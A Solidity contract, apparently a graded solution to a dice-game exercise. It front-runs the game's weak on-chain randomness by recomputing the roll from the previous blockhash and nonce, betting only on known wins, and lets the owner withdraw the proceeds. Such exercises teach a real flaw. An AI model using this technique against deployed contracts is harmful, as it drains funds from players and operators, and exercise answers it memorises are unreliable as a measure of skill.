pragma solidity >=0.8.0 <0.9.0; //Do not change the solidity version as it negatively impacts submission grading
//SPDX-License-Identifier: MIT

import "hardhat/console.sol";
import "./DiceGame.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

contract RiggedRoll is Ownable {
    /////////////////
    /// Errors //////
    /////////////////

    error NotEnoughETH(uint256 required, uint256 available);
    error NotWinningRoll(uint256 roll);
    error InsufficientBalance(uint256 requested, uint256 available);
    error WithdrawFailed(address to, uint256 amount);

    //////////////////////
    /// State Variables //
    //////////////////////

    DiceGame public diceGame;

    ///////////////////
    /// Constructor ///
    ///////////////////

    constructor(address payable diceGameAddress) Ownable(msg.sender) {
        diceGame = DiceGame(diceGameAddress);
    }

    ///////////////////
    /// Functions /////
    ///////////////////

    // Accept plain ETH transfers: used to fund the contract and to receive the prize.
    receive() external payable {}

    /// @notice Rolls the dice only when the outcome is already known to be a win.
    function riggedRoll() external {
        uint256 required = 0.002 ether;
        uint256 available = address(this).balance;
        if (available < required) revert NotEnoughETH(required, available);

        // Same inputs as DiceGame.rollTheDice(). Both calls run in the same block, so blockhash matches.
        bytes32 prevHash = blockhash(block.number - 1);
        bytes32 hash = keccak256(abi.encodePacked(prevHash, address(diceGame), diceGame.nonce()));
        uint256 roll = uint256(hash) % 16;
        if (roll > 5) revert NotWinningRoll(roll);

        diceGame.rollTheDice{ value: required }();
    }

    /// @notice Sends ETH won by this contract to `_addr`.
    function withdraw(address _addr, uint256 _amount) external onlyOwner {
        uint256 available = address(this).balance;
        if (_amount > available) revert InsufficientBalance(_amount, available);

        (bool success, ) = payable(_addr).call{ value: _amount }("");
        if (!success) revert WithdrawFailed(_addr, _amount);
    }
}
